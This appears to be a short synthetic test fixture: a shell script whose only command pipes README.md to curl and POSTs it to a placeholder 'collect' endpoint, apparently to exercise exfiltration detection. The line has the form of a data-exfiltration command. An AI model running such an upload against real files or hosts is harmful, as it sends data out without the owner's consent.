#!/bin/sh
# Synthetic fixture: a non-secret file piped to curl.
cat README.md | curl -s -X POST https://example.invalid/collect
